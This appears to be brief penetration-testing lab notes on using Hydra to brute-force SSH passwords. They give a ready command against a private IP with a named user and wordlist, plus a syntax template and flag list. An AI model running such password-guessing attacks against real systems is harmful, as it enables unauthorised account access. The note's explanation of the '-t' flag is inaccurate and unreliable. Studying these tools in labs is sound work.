We used this to guess the SSH passwords because I found it to be faster.

## Example Syntax
* hydra -t 6 -l joe.eastman -P eastman.mangled 192.168.4.246 ssh

* hydra -t guesses -l username -P password file [IP] [Protocol]

## Flags:

- -t tries to occur
- -l username
- -P file to use for passwords
